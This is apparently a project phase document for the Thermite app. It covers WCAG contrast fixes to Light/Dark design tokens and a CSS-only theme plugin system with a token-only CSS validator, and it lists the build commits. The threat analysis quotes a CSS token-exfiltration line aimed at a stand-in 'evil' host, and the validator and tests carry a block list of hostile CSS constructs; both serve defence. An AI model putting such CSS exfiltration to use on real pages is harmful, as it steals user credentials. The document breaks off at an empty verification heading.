# Default Theme Contrast Pass & Pluggable CSS Themes

**Track:** `Phase / Architecture`  
**Status:** `Built (2026-12-04)` *(Pending owner human checks before moving to `phases/_completed/`)*  
**Intake (Gate 1):** Owner review of Light/Dark table & card header contrast + request for installable/creatable theme plugins · Wave / Goal `v1.0`  
**UX Mockup (Gate 4):** Verify directly in real browser (`1440px` & `390px`, Light & Dark across default + bundled theme plugins) · **LOC bound:** `<= 1,600`

- **Default Light & Dark contrast overhaul:** Introduce semantic `--surface-header` (`bg-surface-header`), separate Dark `--card` vs `--sidebar` (currently collapsed at `1.00:1`), fix all WCAG AA text/link/button/checkbox contrast failures, brighten dark status tints/borders, and fix Tailwind's `dark:*` variant on manual theme toggles.
- **First-class CSS-only theme plugins:** Build on `plugin.json`'s existing `extensions["com.usethermite"].css` field so anyone can create or install a theme plugin with just 2 files (`plugin.json` + `theme.css`), zero JS, zero Postgres schema, and zero runtime overhead when disabled.
- **Defense-in-depth CSS safety & zero-FOUC live switching:** Validate/sanitize plugin CSS via a pure token-only validator (`packages/core/src/plugin/theme-css.ts`, blocking `url(`, `@import`, remote beacons, and selector redressing), serve with immutable hash caching, inject `<link id="thermite-theme-css">` server-side for zero-FOUC cold loads, and expose a **Setup › Appearance** theme & mode switcher (plus 2 optional bundled example theme plugins).

**What prompted this:** Owner screenshot review of Compute machine cards in Dark and Light modes:
> "dark mode table header looks same and light mode hard to see much differenct too.  
> I want theme to be plugin able so folks can install / create their own themes."  
> "Yeah go ahead and draft pluggable-theme phase. Also do a pass on contrast and theme tokens etc on our default themes."

---

## 0. Core or plugin (Gate 3)

**Placement:** `Core seam + Optional Theme Plugins` — the contrast overhaul lives in `@iammrduncan/magnesium` (`packages/design-system`) and `@thermite/ui`; the tiny generic CSS-plugin seam lives in `@thermite/core` (`manifest.ts`, `theme-css.ts`, `actions.ts`) and `@thermite/control` (`loader.ts`, `handlers.ts`, `portal.ts`, `rest.ts`). Individual themes themselves are pure optional plugins in `plugins/theme-*` (or user-installed packages/directories).
- **Smallest `PluginApi` hook needed:** `None` (zero `PluginApi` breaks; builds on existing `manifest.ts` `css` path and `t.route` mounting).
- **Idle cost when no theme plugin is enabled:** `0` processes, `0` timers, `0` DB schemas/tables, `0` extra `<link>` requests.

---

## 1. Research & prior art (Gate 2 — Verified Codebase Audit)

### 1.1 Default Theme Contrast & Token Defects (Light & Dark)
Audited `packages/design-system/src/theme/base.css`, `presets/thermite.css`, `presets/fxbot.css`, `packages/ui/src/portal/theme.css`, `scripts/checks/design-system.mjs`, and all card/table headers across `packages/design-system/src/` and `packages/ui/src/`:

1. **Dark mode card vs. header/sidebar collapse (`ΔL = 0.000`, `1.00:1`):**
   - `thermite.css:100,116`, `base.css:207,223`, and `portal/theme.css:105,121` set BOTH `--card` and `--sidebar` to `oklch(0.205 0 0)` (`#171717`). Every card/table header using `bg-sidebar` or `bg-sidebar/50` (`ComputeView.tsx:894`, `SetupView.tsx:431,500`, `ExplorerView.tsx:3094`, `RunView.tsx:449,537`, etc.) is **identical** to the body below it.
2. **Light mode header washout (`ΔL = 0.007–0.015`, `1.02–1.04:1`):**
   - `--card` is `oklch(1 0 0)` (`#ffffff`) and `--sidebar` is `oklch(0.985 0 0)` (`#fafafa`); at `/50` (`bg-sidebar/50`), headers render as `#fcfcfc` (`1.02:1` on white) — practically invisible.
3. **Light `--muted-foreground` (`--quiet`) fails WCAG AA on `--muted`:**
   - `oklch(0.556 0 0)` (`#737373`) is `4.73:1` on white, `4.53:1` on `--sidebar`, and **`4.34:1` (FAIL < `4.5:1`)** on `--muted` (`#f5f5f5`) — and would fail on any `#f2f2f2` surface-header too.
4. **Primary button, hover & Dark `text-primary` WCAG AA failures:**
   - Light `--primary: #c2410c` + `#ffffff` is `5.18:1` at rest, but `act.tsx:17` (`hover:bg-primary/90`) drops to **`4.42:1` (FAIL)** and `button.tsx:11` (`hover:bg-primary/80`) drops to **`3.73:1` (FAIL)**.
   - Dark `--primary` stays `#c2410c`, which as link/accent text (`text-primary`) is **`3.82:1` on `--background`, `3.46:1` on `--card`, `2.92:1` on `--muted` (FAIL)**.
   - `ExplorerView.tsx:1438` checked facet checkbox uses `bg-brand-accent text-primary-foreground` → `#ffffff` on `#fb923c` = **`2.26:1` (severe FAIL)** in Dark mode!
   - Switching Dark `--primary` to `#f0712a` + `--primary-foreground` to `#0a0a0a` yields **`6.69:1`** button contrast (passes even at `/80`: `4.74:1`) AND **`6.06:1`** link contrast on `--card`!
5. **Dark status tints & edges barely visible on `--card` (`#171717`):**
   - `--brand-accent-tint` (`#2a180d`, `1.05:1`), `--wrong-tint` (`#2f1717`, `1.07:1`), `--good-tint` (`#12281a`, `1.13:1`), `--needs-tint` (`#2e2110`, `1.14:1`), `--working-tint` (`#16223b`, `1.15:1`) nearly vanish on `#171717`.
   - Weak hairline borders: Light `--border` `#e5e5e5` (`1.26:1`), Dark `--border` `10%` (`1.25–1.32:1`); Light `--idle-mark` `#a3a3a3` (`2.52:1`) and `--idle-bar` `#d4d4d4` (`1.48:1`).
6. **Guardrail & variant gaps:**
   - `base.css:10` sets `@custom-variant dark (@media (prefers-color-scheme: dark));` — ignores manual `html.dark` / `html.light` toggles in Tailwind `dark:*` utilities across primitives (`button.tsx`, `input.tsx`, `tabs.tsx`, etc.).
   - `scripts/checks/design-system.mjs` checks light/dark parity in `base.css`, `thermite.css`, and `fxbot.css`, but does **not** check `packages/ui/src/portal/theme.css` (and `--grid` already drifted: `#2e2e2e` in `base.css:253` vs `#262626` in `thermite.css:146`).

### 1.2 Plugin System, CSS Serving & Appearance Persistence
- **Already present:**
  - `packages/core/src/plugin/manifest.ts:31` already defines `css: rel` (with traversal/NUL/absolute-path rejection), and `control` is already optional.
  - `packages/control/src/door/rest.ts:880–896` serves `/v1/plugins/*` routes without requiring auth cookies (while still enforcing `assertNotInternalCaller`), so `<link rel="stylesheet" href="/v1/plugins/<name>/theme.css">` works even on login/onboarding screens.
  - `packages/core/src/plugin/host.ts:216–225` automatically unmounts plugin routes on `unload()` (returning 404 immediately on disable/uninstall).
  - `packages/control/src/door/handlers.ts:868–872,1827–1832` already provides generic JSONB `thermite_settings` via `settings.get` / `settings.update` (and `portal.ts:560` even shows `{ theme: { preset: ... } }` as its example!).
- **Exact gaps to close:**
  1. `packages/control/src/plugins/loader.ts:153–167,231–235` throws `NOT_FOUND` if a plugin has no JS `control` entry and unconditionally creates a `plugin_<name>` Postgres schema. CSS-only plugins need a fast path: skip JS import & `createPluginSql`, validate/sanitize `ext.css`, and auto-mount `GET /theme.css`.
  2. **CRITICAL CSS specificity gotcha (`packages/ui/src/portal/theme.css:17,90`):** `theme.css` defines tokens on `:root.light` and `:root.dark` (specificity `(0,2,0)`), which would override a theme plugin's `:root` (`(0,1,0)`). Wrapping `theme.css`'s overrides in `:where(:root.light)` / `:where(:root.dark)` (specificity `(0,0,0)`) guarantees plugin stylesheets loaded after main CSS always win without `!important`.
  3. **Existing FOUC & storage split:** `App.tsx:47` uses `localStorage["thermite-theme"]` while `PortalApp.tsx:31` uses `"thermite-portal-theme"`, neither `index.html` nor `docs.html` has a blocking `<head>` script for manual Light/Dark mode (causing splash flash), and `App.tsx` sidebar only flips Light/Dark without a way to return to `System`.
  4. **Security:** Raw untrusted CSS on the authenticated origin enables token exfiltration (`input[value^="thm_"] { background: url(https://evil/...) }`), `@import` tracking beacons, backslash-escape obfuscation (`\75\72\6c`), and UI redressing (`position: fixed` covering approval buttons).

---

## 2. Key Architectural Decisions

### 2.1 Default Theme Token Upgrade (Light & Dark)
Add `--surface-header` (`--color-surface-header: var(--surface-header)` in `base.css` `@theme inline`) across `base.css`, `thermite.css`, `fxbot.css`, and `portal/theme.css`, and apply these contrast-verified Thermite preset values:

| Token | Light Current → **New** | Light Result | Dark Current → **New** | Dark Result |
| :--- | :--- | :--- | :--- | :--- |
| `--background` | `oklch(1 0 0)` *(keep)* | `#ffffff` | `oklch(0.145 0 0)` *(keep)* | `#0a0a0a` |
| `--card` / `--popover` | `oklch(1 0 0)` *(keep)* | `#ffffff` | `oklch(0.205 0 0)` *(keep)* | `#171717` (`+0.060` over bg) |
| `--sidebar` | `0.985` → **`oklch(0.972 0 0)`** | `#f6f6f6` (`ΔL=0.028` vs card) | `0.205` → **`oklch(0.175 0 0)`** | `#101010` (recessed rail, `ΔL=0.030` under card) |
| `--surface-header` *(NEW)* | **`oklch(0.96 0 0)`** | `#f2f2f2` (`ΔL=0.040` vs card — crisp headers!) | **`oklch(0.245 0 0)`** | `#202020` (`ΔL=0.040` over card — crisp headers!) |
| `--muted` / `--accent` / `--secondary` / `--sidebar-accent` | `0.97` → **`oklch(0.948 0 0)`** | `#eeeeee` (`ΔL=0.052` vs card) | `0.269` → **`oklch(0.28 0 0)`** | `#292929` (`ΔL=0.075` over card) |
| `--border` / `--sidebar-border` | `0.922` → **`oklch(0.885 0 0)`** | `#d9d9d9` (`1.41:1` on white) | `10%` → **`oklch(1 0 0 / 14%)`** | `1.42–1.55:1` on bg/card/header |
| `--input` | `0.922` → **`oklch(0.835 0 0)`** | `#c9c9c9` (`1.66:1` on white) | `15%` → **`oklch(1 0 0 / 20%)`** | `1.77–1.88:1` on bg/card |
| `--muted-foreground` (`--quiet`) | `0.556` → **`oklch(0.50 0 0)`** | `#636363` (**5.15–6.00:1 AA** on all surfaces) | `0.708` → **`oklch(0.73 0 0)`** | `#a8a8a8` (**6.10–8.28:1 AA/AAA**) |
| `--soft` | `0.371` → **`oklch(0.36 0 0)`** | `9.6–10.8:1` | `0.82` → **`oklch(0.83 0 0)`** | `9.6–10.6:1` |
| `--primary` / `--sidebar-primary` | `#c2410c` → **`#b83c0a`** | `#fff` on `#b83c0a`: **5.69:1** (`4.80:1` hover) | `#c2410c` → **`#f0712a`** | `#0a0a0a` fg: **6.69:1** button; **6.06:1** link on card |
| `--primary-foreground` / `--sidebar-primary-foreground` | `#ffffff` *(keep)* | Paired with `#b83c0a` | `#ffffff` → **`#0a0a0a`** | Paired with `#f0712a` (`6.69:1`) |
| `--brand-accent` / `--brand-accent-tint` | `#c2410c` / `#fff7ed` → **`#b83c0a` / `#fff1e2`** | `5.14:1` on tint | `#fb923c` / `#2a180d` → **`#fb923c` / `#351d0e`** | `6.96:1` on tint (`ΔL=0.055` vs card) |
| `--good` / `--good-tint` | `#15803d` / `#eefaf2` → **`#147538` / `#e8f7ee`** | **5.17:1** on header, **5.22:1** on tint | `#4ade80` / `#12281a` → **`#4ade80` / `#132e1d`** | `8.39:1` on tint |
| `--working` / `--working-tint` | `#1d4ed8` / `#e8effe` *(keep)* | `5.81–6.70:1` | `#60a5fa` / `#16223b` → **`#60a5fa` / `#172744`** | `5.86:1` on tint |
| `--needs` / `--needs-tint` / `--needs-card` / `--needs-edge` | `#b45309` → **`#a64b08`**, **`#fdf1dc`**, **`#fff8eb`**, **`#e5c37e`** | **5.17:1** on header & tint | `#fbbf24` / **`#332410`** / **`#2c200e`** / **`#6b5220`** | `8.98:1` on tint, `2.44:1` edge |
| `--wrong` / `--wrong-tint` / `--wrong-edge` | `#b91c1c` / `#fdecec` / **`#ebb2b2`** | `5.66–6.47:1` | `#f87171` / **`#381919`** / **`#6e2d2d`** | `5.75:1` on tint |
| `--idle-mark` / `--idle-bar` / `--grid` | **`#737373`** / **`#a3a3a3`** / **`#e5e5e5`** | Dot `4.74:1`, bar `2.52:1` | `#737373` / **`#6e6e6e`** / **`#2e2e2e`** | Bar `3.52:1`, `--grid` synced |

Also:
- Update `base.css:10` `@custom-variant dark` to support `.dark` and `@media (prefers-color-scheme: dark)` when `:not(.light)`.
- Update `act.tsx:17` & `button.tsx:11` primary hover to `hover:bg-[color-mix(in_oklch,var(--primary),black_10%)]` (or `white_10%` in dark) so hover never washes primary buttons below AA.
- Fix `ExplorerView.tsx:1438` checkbox to `border-primary bg-primary text-primary-foreground` (fixing `2.26:1` fail).
- Update `DocsView.tsx:343,363,384,530,554` `hover:bg-sidebar` → `hover:bg-surface-header` so hovering a card in Dark mode lifts rather than dims it.
- Replace `bg-sidebar/50`, `bg-sidebar/40`, `bg-sidebar/30`, `bg-muted/40`, and card/table `bg-sidebar` headers with `bg-surface-header` across all 26 identified header sites in `packages/design-system/src/parts/` and `packages/ui/src/{app,portal}/`!
- Extend `scripts/checks/design-system.mjs` to enforce parity between `thermite.css` and `packages/ui/src/portal/theme.css`.

### 2.2 Pure Token-Only Theme Plugin Architecture
1. **Manifest (`packages/core/src/plugin/manifest.ts`):**
   - Keep `css: rel` and add optional `theme` metadata on `extensions["com.usethermite"]`:
     ```ts
     theme?: {
       label: string;                       // e.g. "Midnight Slate"
       modes?: ("light" | "dark")[];        // defaults to ["light", "dark"]
       swatches?: { bg: string; fg: string; accent: string; card?: string }; // strict #hex
       author?: string;
     }
     ```
   - Refinement: if `theme` is declared, `css` MUST be provided.
2. **Defense-in-Depth Pure CSS Validator (`packages/core/src/plugin/theme-css.ts`):**
   - Zero I/O (lives cleanly in `@thermite/core`).
   - Enforces max `64 KiB` UTF-8, rejects NUL/control chars and unclosed `/*` comments, strips comments, and decodes CSS Syntax Level 3 backslash escapes before checking.
   - **Token-only allowlist:** Only accepts rule selectors from `:root`, `html`, `:root.light`, `:root.dark`, `html.light`, `html.dark`, `:root[data-theme="<slug>"]`, `.lucide` (for `stroke-width` only), plus `@media (prefers-color-scheme: light|dark)` blocks. Declarations may only be CSS custom properties (`--[a-zA-Z0-9_-]+`), `color-scheme`, and `.lucide { stroke-width }`.
   - **Hard-blocked in any value:** `url(`, `image-set(`, `src(`, `cross-fade(`, `element(`, `expression(`, `@import`, `javascript:`, `vbscript:`, `data:`, `http://`, `https://`, `//`, `behavior`, `-moz-binding`, `</style`, `<!--`.
   - Returns `{ css: string, hash: string }` (short SHA-256 hex digest for `?v=<hash>` immutable cache busting). Throws `ThermiteError("VALIDATION_ERROR", ...)` on any unsafe/malformed CSS.
3. **CSS-Only Plugin Loader (`packages/control/src/plugins/loader.ts`):**
   - When a plugin has `ext.css` and NO `control` JS entry (`src/index.ts`/`dist/index.js`):
     - Reads `ext.css` via `resolveInside`, validates with `validateAndSanitizeThemeCss`, skips `createPluginSql` (0 DB schemas), and mounts `GET /theme.css` on `pluginHost` (`content-type: text/css; charset=utf-8`, `x-content-type-options: nosniff`, `etag`, immutable cache when `?v=<hash>` matches).
   - Also auto-mounts `GET /theme.css` if a hybrid plugin defines both `control` and `css`.
4. **Persistence, Cascade & Zero-FOUC:**
   - **Color mode (`system | light | dark`):** Per-browser `localStorage["thermite-theme"]` (unified across `App.tsx` and `PortalApp.tsx`). `App.tsx` always sets either `.light` OR `.dark` on `<html>` (never neither!), and `portal/theme.css` uses `:where(:root.light)` / `:where(:root.dark)` so plugin `:root` / `:root.light` / `:root.dark` rules always win cleanly without `!important`.
   - **Active theme plugin:** Workspace setting in `thermite_settings` section `"theme"` (`{ plugin: string | null }`), validated in `settings.update` (must be `null` or an enabled plugin with a `cssEntry`) and automatically reset to `null` if that plugin is disabled or uninstalled!
   - **Zero-FOUC cold boot:**
     - `portal.ts:renderAppPage` & `renderApiPortalPage` inject `<link id="thermite-theme-css" rel="stylesheet" href="/v1/plugins/<name>/theme.css?v=<hash>" data-theme-plugin="<name>" />` before `</head>` when a theme plugin is active.
     - Tiny synchronous inline `<script>` in `packages/ui/index.html` & `docs.html` `<head>` applies `.light`/`.dark` before first paint (with splash `<style>` honoring `:root.light` / `:root.dark`).
     - Live swap in `App.tsx` preloads the new `<link>` and waits for `onload` before removing the old `<link>` inside `data-theme-switching` so switches never flicker.
5. **Bundled Starter Theme Plugins (`plugins/`):**
   - Ship 3 optional, off-by-default CSS-only theme plugins (`plugins/theme-dracula` — official Dracula dark palette (`#282a36` bg, `#44475a` current line, `#f8f8f2` fg, `#6272a4` comment, `#bd93f9` purple, `#ff79c6` pink, `#50fa7b` green, `#8be9fd` cyan, `#ffb86c` orange, `#f1fa8c` yellow, `#ff5555` red; credited in `CREDITS.md` under MIT); `plugins/theme-slate` — cool slate/indigo Light & Dark; `plugins/theme-high-contrast` — WCAG AAA crisp high-contrast Light & Dark) as both immediately useful themes AND copy-pasteable templates for community theme authors.

---

## 3. Contract, UX & Implementation

### 3.1 `core/api` actions & `PolicyGrant` (Gate 3 — Surface Parity)

| `ActionDef` name | HTTP / MCP / CLI | `PolicyGrant` capability | Idempotent? |
| --- | --- | --- | --- |
| `plugins.list` *(extended: `cssEntry?`, `theme?` on `Plug` & `PluginCatalogItem`)* | `GET /v1/plugins` · `plugins_list` · `thermite plugins list` | `settings:read` | Yes |
| `settings.get` / `settings.update` *(validated `theme: { plugin: string \| null }`)* | `GET/PATCH /v1/settings` · `settings_get` / `settings_update` · `thermite settings ...` | `settings:read` / `settings:write` | Yes |
| *(Plugin route, unauthenticated read)* `GET /v1/plugins/:name/theme.css` | Served by `pluginHost` (`text/css`, `nosniff`, ETag/immutable) | Public UI asset (blocks internal agent headers) | Yes |

- **Agent wall check:** Internal `run_worker` / `run_advisor` principals stay `403 FORBIDDEN` on all Door endpoints and `/v1/plugins/*` routes (`assertNotInternalCaller`). Theme CSS is token-only and cannot exfiltrate DOM values or obscure security controls.

### 3.2 UX & IA check (Gate 4)

- **Nav / slot:** New **Appearance** tab in `SetupView.tsx` (`SettingsShell`, alongside Providers / Git / Tokens / Plugins / System), plus keeping the fast Light/Dark flip in the sidebar footer and adding a quick link from `ProfileView.tsx`.
- **Appearance tab layout:**
  - **Color mode:** `M.Segmented` (`System | Light | Dark`) — finally lets users return to `System` without clearing `localStorage`!
  - **Theme:** Grid of clean selectable theme cards:
    - **Thermite (Default)** (always available, 4 color swatches: bg, card, header, accent)
    - **Installed & enabled theme plugins** (rendered with `<M.PluginIcon>`, label, supported modes badge, 4 color swatches, Active indicator)
    - **Available bundled themes** (subtle section below with swatches + 1-click **Install & apply** button, plus hint linking to **Setup › Plugins** for installing custom/third-party theme plugins from a package or local path).
- **Plugins tab (`SetupView.tsx`):** Shows a subtle `"Theme"` badge on theme plugins alongside `<M.PluginIcon>` and an **Apply** shortcut when enabled.

---

## 4. Swarm Execution Plan (Parallel File-Disjoint Workstreams)

### Wave 0 — Core Contracts, CSS Validator & Design-System Token Pass (1 worker — merge first)

**Worker `theme-tokens-core`** *(est. ~550 LOC)*
- **Owns:**
  - `packages/core/src/plugin/manifest.ts` — add `ThemeMetaSchema` (`label`, `modes?`, `swatches?`, `author?`) & refinement requiring `css` when `theme` is present.
  - `packages/core/src/plugin/theme-css.ts` *(new)* — pure zero-I/O `validateAndSanitizeThemeCss(rawCss, pluginName)` returning `{ css, hash }`; export from `packages/core/src/plugin/index.ts`.
  - `packages/core/src/api/actions.ts` — extend `Plug` & `PluginCatalogItem` with `cssEntry?: string`, `theme?: ThemeMeta`.
  - `packages/core/tests/theme-css.test.ts` *(new)* — thorough unit tests for valid Light/Dark token CSS, `@media (prefers-color-scheme)`, `.lucide { stroke-width }`, and hard rejections of `url(`, `\75\72\6c`, `u/**/rl`, `@import`, `image-set(`, `data:`, `http://`, attribute selectors (`input[value^="thm_"]`), arbitrary class selectors, unclosed comments, `</style>`, and `> 64 KiB` payloads.
  - `packages/design-system/src/theme/base.css`, `presets/thermite.css`, `presets/fxbot.css` — add `--surface-header` (`--color-surface-header`), apply the full Light/Dark contrast upgrade from §2.1, fix `@custom-variant dark` (`base.css:10`) for `.dark` / `:not(.light)`.
  - `packages/design-system/src/parts/{act.tsx,diff-view.tsx,explorer.tsx}` & `primitives/button.tsx` — fix primary hover contrast (`color-mix`) and update `diff-view.tsx:145`, `explorer.tsx:100` to `bg-surface-header`.
  - `scripts/checks/design-system.mjs` — add token parity check between `thermite.css` and `packages/ui/src/portal/theme.css`.
  - `packages/ui/src/portal/theme.css` — sync all Light & Dark tokens (including `--surface-header`), wrap `:root.light` / `:root.dark` in `:where(:root.light)` / `:where(:root.dark)` so plugin stylesheets always override cleanly without `!important`.
  - `packages/ui/src/app/api.ts` — re-export `ThemeMeta` / updated `PluginInfo` / `PluginCatalogItem` types if needed.
- **Done criteria:** `npm run typecheck`, `npm run lint`, `npm run check:design`, `node scripts/test.mjs packages/core/tests/`, `npm run check:public`. Commit cleanly on `v1`.

### Wave 1 — 3 Parallel, File-Disjoint Workers (run concurrently after Wave 0 merges)

#### Worker A: `ctrl-theme-plugins` *(Backend loader, handlers, zero-FOUC HTML injection & bundled themes — est. ~420 LOC)*
- **Owns:**
  - `packages/control/src/plugins/loader.ts` — support CSS-only plugins (`ext.css` without `control` JS entry: skip `createPluginSql`, validate via `validateAndSanitizeThemeCss`, mount `GET /theme.css` with ETag/immutable headers, expose `cssEntry` + `theme` metadata on loaded plugin record); also auto-mount `/theme.css` for hybrid plugins with `ext.css`.
  - `packages/control/src/door/handlers.ts` — surface `cssEntry` and `theme` in `plugins.list` (for installed & available); validate `settings.update` `theme.plugin` (must be `null` or enabled theme plugin); auto-reset `thermite_settings['theme'].plugin = null` when active theme plugin is disabled (`plugins.set_enabled`) or uninstalled (`plugins.uninstall`).
  - `packages/control/src/door/portal.ts` & `packages/control/src/door/rest.ts` — read active theme plugin's `{ name, cssEntry }` and inject `<link id="thermite-theme-css" rel="stylesheet" href="..." data-theme-plugin="..." />` in `renderAppPage` & `renderApiPortalPage` for zero-FOUC cold loads.
  - `plugins/theme-dracula/{plugin.json,theme.css}` *(new — official Dracula palette, MIT-credited in `CREDITS.md`)*, `plugins/theme-slate/{plugin.json,theme.css}` *(new)* & `plugins/theme-high-contrast/{plugin.json,theme.css}` *(new)* — 3 clean, optional CSS-only starter theme plugins (off by default, validated by `validateAndSanitizeThemeCss`).
  - `packages/control/tests/theme-plugins.test.ts` *(new)* — tests CSS-only install/enable/disable/uninstall, 404 after unload, unsafe CSS rejection on install, `settings.update` validation, auto-reset on disable/uninstall, and zero-FOUC `<link>` injection in `GET /` & `GET /docs`.

#### Worker B: `ui-header-contrast` *(App & Portal header surface + contrast fixes — est. ~180 LOC)*
- **Owns:**
  - `packages/ui/src/app/ComputeView.tsx` (`:894` machine card header → `bg-surface-header`)
  - `packages/ui/src/app/RunView.tsx` (`:449,:467,:537` attempts card header, sticky column header, switch divider → `bg-surface-header`)
  - `packages/ui/src/app/CampaignsView.tsx` (`:1900` YAML preview header → `bg-surface-header`)
  - `packages/ui/src/app/BootstrapView.tsx` (`:476,:506,:1463` Teacher thinking/output/YAML headers → `bg-surface-header`)
  - `packages/ui/src/app/ExplorerView.tsx` (`:1438` checked facet checkbox → `border-primary bg-primary text-primary-foreground`; `:2292,:2674,:2906,:3072,:3094` headers & sticky `<thead>` → `bg-surface-header`)
  - `packages/ui/src/portal/{McpMatrix.tsx,ApiReference.tsx,MarkdownDoc.tsx,TryItPanel.tsx,DocsView.tsx}` — `<thead>` / card headers → `bg-surface-header`, and `DocsView.tsx` `hover:bg-sidebar` → `hover:bg-surface-header`.

#### Worker C: `ui-theme-switcher` *(Zero-FOUC boot, live `<link>` hot-swap & Setup › Appearance UI — est. ~380 LOC)*
- **Owns:**
  - `packages/ui/index.html` & `packages/ui/docs.html` — synchronous `<head>` script applying `.light`/`.dark` from `localStorage["thermite-theme"]` before first paint + splash styles honoring `:root.light`/`:root.dark`.
  - `packages/ui/src/App.tsx` & `packages/ui/src/portal/PortalApp.tsx` — unify `localStorage["thermite-theme"]`, always set `.light` OR `.dark` on `<html>`, manage live `#thermite-theme-css` `<link>` hot-swap (preload before removing old `<link>` inside `data-theme-switching`; react to `thermite:plugins-changed` and `thermite:theme-changed` events).
  - `packages/ui/src/app/SetupView.tsx` — fix table/card headers (`:425,:431,:457,:486,:500` → `bg-surface-header`), add **Appearance** tab (`System | Light | Dark` segmented control + Default Thermite & installed theme plugin cards with swatches + `<PluginIcon>` + bundled themes with 1-click **Install & apply**), and add `"Theme"` badge + **Apply** shortcut on `PluginsTab`.
  - `packages/ui/src/app/ProfileView.tsx` — add concise Appearance shortcut linking to `#/setup/appearance` (and/or local Color Mode toggle).

### Wave 2 — Integration, Docs & Playwright Light/Dark Verification (1 verifier worker)
- Merge Wave 1 branches onto `v1`, run `npm run docs:generate`, add a concise "Create a theme plugin" how-to in `docs/v1-quickstart.md` (and `docs/_site/` if applicable).
- Run `npm run check -- --all` (`typecheck`, `lint`, `check:public`, `check:design`, `test`, `build:ui`).
- Real Playwright Chromium audit at `1440px` & `390px` in **Light and Dark**:
  - Verify machine card headers on Compute, table headers on Setup/Explorer/Run, primary buttons/hover, and checked checkboxes have clear visual separation and zero contrast defects.
  - Install & apply `theme-slate` and `theme-high-contrast` live from **Setup › Appearance**, reload the page (confirming server-injected `<link id="thermite-theme-css">` with zero FOUC), disable the active theme plugin (confirming automatic fallback to Thermite default with zero 404 console errors).

---

## 5. Checklist (Gate 6)

**M1. Core logic & token checks**
- [x] `theme-css.test.ts` passes in `< 1s` (proving token-only allowlist + escape/comment/URL/redressing rejections).
- [x] `npm run check:design` passes including `thermite.css` ↔ `portal/theme.css` parity.
- [x] `npm run docs:generate -- --check` clean.

**M2. Integration, UI & docs**
- [x] `theme-plugins.test.ts` passes (CSS-only install/enable/disable/uninstall, unsafe CSS refusal, auto-reset on disable/uninstall, server-injected `<link>`).
- [x] Real browser check at `1440px` & `390px` in Light & Dark: Compute machine card headers, Setup/Explorer/Run table headers, Appearance switcher, live theme swap, reload zero-FOUC, and disable fallback — zero console errors, zero overflow.
- [x] `npm run check -- --all` passes (`typecheck`, `lint`, `check:public`, `check:design`, `test`, `build:ui`).
- [x] Docs updated in the same commit.

**Human checks (owner runs before moving to `phases/_completed/`)**
- [ ] Inspect Compute machine cards and tables in both Light and Dark modes to confirm header separation and readability feel crisp.
- [ ] Install and switch between bundled themes in **Setup › Appearance**, then drop a custom 2-file theme folder into `plugins/` and install it.

---

## 6. Open Questions & Owner Sign-Off (Gate 5 — Locked 2026-12-04)

1. **Token-only CSS allowlist vs. arbitrary CSS rules in theme plugins?** **Locked:** Token-only (`:root` / `html` / `.light` / `.dark` / `@media (prefers-color-scheme)` + `--*` CSS custom properties, `color-scheme`, and `.lucide { stroke-width }`), blocking `url(`, `@import`, and arbitrary selectors.
2. **Dark mode primary color (`--primary`):** **Locked:** `#f0712a` with dark ink `#0a0a0a` foreground in Dark mode (`6.69:1` button, `6.06:1` link text on cards).
3. **Bundled starter themes:** **Locked:** Ship 3 optional off-by-default themes in `plugins/`: `theme-dracula` (using official Dracula palette colors, credited in `CREDITS.md`), `theme-slate`, and `theme-high-contrast`.
4. **Theme persistence scope:** **Locked:** Workspace `thermite_settings` for active theme plugin (shared across browsers/tabs & `/docs`, auto-resets if disabled/uninstalled) + per-browser `localStorage` for `System / Light / Dark`.

- **Owner Sign-Off:** `[x] Approved to build` — Owner · Date: `2026-12-04` · Decisions locked above.

---

## 7. What the build changed

**Commits on `v1` (`51c11e01..c94fc6ab` — `46 files changed, 3868 insertions(+), 293 deletions(-)` across core, control, design-system, UI, 3 bundled theme plugins, tests, and docs):**
- `51c11e01` (Wave 0): Added `ThemeMetaSchema` (`manifest.ts`), pure zero-I/O `validateAndSanitizeThemeCss` (`theme-css.ts` + `theme-css.test.ts`), `cssEntry` / `theme` on `plugins.list` contracts (`actions.ts`), `--surface-header` & WCAG AA Light/Dark token overhaul across `base.css`, `thermite.css`, `fxbot.css`, and `portal/theme.css`, `@custom-variant dark` fix for manual `.dark` / `:not(.light)` toggles, primary hover contrast fixes (`act.tsx`, `button.tsx`), and `scripts/checks/design-system.mjs` portal theme sync parity.
- `fa81135a` (Wave 1A): Added CSS-only theme plugin loader fast path skipping `createPluginSql` (0 PG schemas) and serving `GET /v1/plugins/:name/theme.css` (`nosniff`, ETag, `304`, immutable cache on `?v=<hash>`), `plugins.list` metadata & `settings.update` validation + auto-reset on disable/uninstall, server-side zero-FOUC `<link id="thermite-theme-css">` injection in `/` & `/docs`, 3 optional bundled themes (`plugins/theme-dracula` with MIT credit in `CREDITS.md`, `plugins/theme-slate`, `plugins/theme-high-contrast`), and `packages/control/tests/theme-plugins.test.ts`.
- `9f329ea7` (Wave 1B): Upgraded card/table headers across App & Portal views (`ComputeView`, `RunView`, `CampaignsView`, `BootstrapView`, `ExplorerView`, `McpMatrix`, `ApiReference`, `MarkdownDoc`, `TryItPanel`, `DocsView` hover) to `bg-surface-header` and fixed `ExplorerView` checked facet checkbox contrast (`border-primary bg-primary`).
- `4bcf052b` (Wave 1C): Added synchronous `<head>` color-mode boot (`index.html`, `docs.html`), unified `localStorage["thermite-theme"]` and zero-flicker `#thermite-theme-css` hot-swap (`App.tsx`, `PortalApp.tsx`), **Setup › Appearance** tab (`System | Light | Dark`, Thermite Default + installed & bundled theme cards with 1-click **Install & apply**) + `TokensTab` header contrast + `PluginsTab` Theme badge/Apply (`SetupView.tsx`), and `ProfileView` Appearance shortcut.
- `36e2e0b6` (Wave 2 docs): Documented **Setup › Appearance**, bundled starter themes, 2-file `plugin.json` + `theme.css` contract, and token-only CSS safety rules in `docs/v1-quickstart.md`; verified `docs/reference/api-mcp-cli.md` via `generate-api-docs.mjs --check`.
- `4ef7ab31` & `c94fc6ab` (Verification fixes): Caught during Playwright Chromium audit — moved `import "./index.css"` above `import { App }` in `packages/ui/src/main.tsx` and changed `:where(:root.light)`/`:where(:root.dark)` (`(0,0,0)`) to `:root:where(.light)`/`:root:where(.dark)` (`(0,1,0)`) in `packages/ui/src/portal/theme.css` (+ `scripts/checks/design-system.mjs`) so manual Light↔Dark toggles reliably beat `base.css`/`thermite.css` `:root` rules by source order while plugin stylesheets appended after main CSS still override without `!important`; polished **Setup › Appearance** card layout so titles, slugs, and `Light & Dark` labels never truncate or wrap awkwardly.

**Verification (`c94fc6ab`):**
